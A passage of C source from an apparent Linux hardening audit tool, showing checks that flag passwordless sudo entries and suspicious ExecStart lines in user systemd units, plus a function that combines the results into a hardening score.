                lineno++;
                /* Skip comments and whitespace lines */
                {
                    char *p = config_line_content(line);
                    if (!p) continue;
                }
                if (strstr(line, "NOPASSWD") && !strstr(line, "#")) {
                    /* Strip trailing newline for cleaner output */
                    char *nl = strchr(line, '\n');
                    if (nl) *nl = '\0';
                    av_add(&v, 40, AUDIT_HIGH,
                        "A7: NOPASSWD in /etc/sudoers:%d — "
                        "passwordless sudo: %.120s", lineno, line);
                }
            }
            fclose(fp);
        }
    }

    /* Drop-in files under /etc/sudoers.d/ */
    {
        DIR *d;
        errno = 0;
        d = opendir("/etc/sudoers.d");
        if (!d && errno != ENOENT) denied_src = "/etc/sudoers.d";
        if (d) {
            struct dirent *ent;
            while ((ent = readdir(d)) != NULL) {
                char path[512];
                FILE *fp;
                struct stat st;
                if (ent->d_name[0] == '.') continue;
                snprintf(path, sizeof(path), "/etc/sudoers.d/%s", ent->d_name);
                if (stat(path, &st) != 0 || !S_ISREG(st.st_mode)) continue;
                fp = hlse_open_system_file(path);
                if (!fp) continue;
                {
                    char line[2048];
                    int lineno = 0;
                    while (fgets(line, sizeof(line), fp)) {
                        lineno++;
                        {
                            char *p = config_line_content(line);
                            if (!p) continue;
                        }
                        if (strstr(line, "NOPASSWD") && !strstr(line, "#")) {
                            char *nl = strchr(line, '\n');
                            if (nl) *nl = '\0';
                            av_add(&v, 40, AUDIT_HIGH,
                                "A7: NOPASSWD in /etc/sudoers.d/%s:%d — "
                                "passwordless sudo: %.100s",
                                ent->d_name, lineno, line);
                        }
                    }
                }
                fclose(fp);
            }
            closedir(d);
        }
    }

    /* An empty finding list is NOT a pass when nothing was read. /etc/sudoers
     * is 0440 root:root on every mainstream distro, so an unprivileged run
     * reaches this point having opened nothing at all; asserting "no NOPASSWD
     * entries found" there is a claim about a file we never saw, and it is
     * how this check awarded a clean bill to a host granting passwordless
     * root. Say which of the two happened.                                */
    av_coverage(&v, denied_src != NULL);
    if (denied_src)
        av_add(&v, 0, AUDIT_INFO,
               "A7: Cannot read %s — passwordless sudo was NOT checked; "
               "re-run as root", denied_src);
    else if (v.n_findings == 0)
        av_add(&v, 0, AUDIT_PASS,
               "A7: No NOPASSWD entries found in sudoers");
    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * A8: Systemd User-Unit Persistence Detection
 *
 * Attackers plant backdoors as $HOME/.config/systemd/user/ .service files to
 * survive reboots without root. This check scans that directory for unit files
 * the same dangerous ExecStart patterns that A4 watches in cron.
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_systemd_user(void) {
    AuditVerdict v;
    const char *home;
    char unit_dir[512];
    DIR *d;

    memset(&v, 0, sizeof(v));

    home = getenv("HOME");
    if (!home || !home[0]) {
        struct passwd *pw = getpwuid(getuid());
        if (pw) home = pw->pw_dir;
    }
    if (!home || !home[0]) {
        av_coverage(&v, 1);
        av_add(&v, 0, AUDIT_INFO, "A8: HOME unset — cannot check systemd user units");
        return v;
    }

    snprintf(unit_dir, sizeof(unit_dir), "%s/.config/systemd/user", home);
    errno = 0;
    d = opendir(unit_dir);
    if (!d) {
        /* Absent directory = no user units = a genuine pass. Any other errno
         * (EACCES on a hardened home) means the check did not run.        */
        if (errno == ENOENT) {
            av_coverage(&v, 0);
            av_add(&v, 0, AUDIT_PASS, "A8: No user systemd unit directory found");
        } else {
            av_coverage(&v, 1);
            av_add(&v, 0, AUDIT_INFO,
                   "A8: Cannot read %s (%s) — user-unit persistence was "
                   "NOT checked", unit_dir, strerror(errno));
        }
        return v;
    }
    av_coverage(&v, 0);

    {
        struct dirent *ent;
        int found_suspicious = 0;

        while ((ent = readdir(d)) != NULL) {
            char path[640];
            int fd;
            FILE *fp;
            struct stat st;
            char line[2048];
            size_t nlen;

            if (ent->d_name[0] == '.') continue;

            /* Only examine .service, .timer, .socket unit files */
            nlen = strlen(ent->d_name);
            if (nlen < 8) continue;
            {
                const char *e = ent->d_name + nlen;
                int is_unit = (strcmp(e - 8, ".service") == 0)
                           || (strcmp(e - 6, ".timer") == 0)
                           || (strcmp(e - 7, ".socket") == 0);
                if (!is_unit) continue;
            }

            snprintf(path, sizeof(path), "%s/%s", unit_dir, ent->d_name);
            fd = open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK);
            if (fd < 0) continue;
            if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode)) {
                close(fd); continue;
            }
            fp = fdopen(fd, "r");
            if (!fp) { close(fd); continue; }

            while (fgets(line, sizeof(line), fp)) {
                int i;
                char *p = line;
                /* Only scan ExecStart/ExecStartPre lines */
                if (strncmp(p, "ExecStart", 9) != 0 &&
                    strncmp(p, "ExecStartPre", 12) != 0 &&
                    strncmp(p, "ExecStop", 8) != 0) continue;

                for (i = 0; SUSPICIOUS_CRON_PATTERNS[i]; i++) {
                    if (strstr(p, SUSPICIOUS_CRON_PATTERNS[i])) {
                        av_add(&v, 40, AUDIT_HIGH,
                            "A8: Suspicious ExecStart in user unit %s: %.60s",
                            ent->d_name, p);
                        found_suspicious = 1;
                        break;
                    }
                }
            }
            fclose(fp);
        }

        if (!found_suspicious) {
            av_add(&v, 0, AUDIT_PASS,
                   "A8: No suspicious ExecStart patterns in user systemd units");
        }
    }
    closedir(d);
    return v;
}

/* ═══════════════════════════════════════════════════════════════════════
 * Unified audit
 * ═══════════════════════════════════════════════════════════════════════ */

AuditVerdict
hlse_audit_all(void) {
    AuditVerdict combined;
    AuditVerdict parts[8];
    int n = 0, i, j;

    memset(&combined, 0, sizeof(combined));

    parts[n++] = hlse_audit_ssh();
    parts[n++] = hlse_audit_permissions();
    parts[n++] = hlse_audit_dns();
    parts[n++] = hlse_audit_cron();
    parts[n++] = hlse_audit_path();
    parts[n++] = hlse_audit_shellrc();
    parts[n++] = hlse_audit_sudoers();
    parts[n++] = hlse_audit_systemd_user();

    for (i = 0; i < n; i++) {
        for (j = 0; j < parts[i].n_findings
             && combined.n_findings < HLSE_AUDIT_MAX_FINDINGS; j++) {
            combined.findings[combined.n_findings] = parts[i].findings[j];
            combined.n_findings++;
        }
        combined.score += parts[i].score;
        combined.checks_run     += parts[i].checks_run;
        combined.checks_skipped += parts[i].checks_skipped;
    }
    if (combined.score > 100) combined.score = 100;
    return combined;
}

int
hlse_audit_hardening_index(const AuditVerdict *v) {
    int risk;
    if (!v) return 0;
    risk = v->score;
    if (risk < 0) risk = 0;
    if (risk > 100) risk = 100;
    return 100 - risk;
}
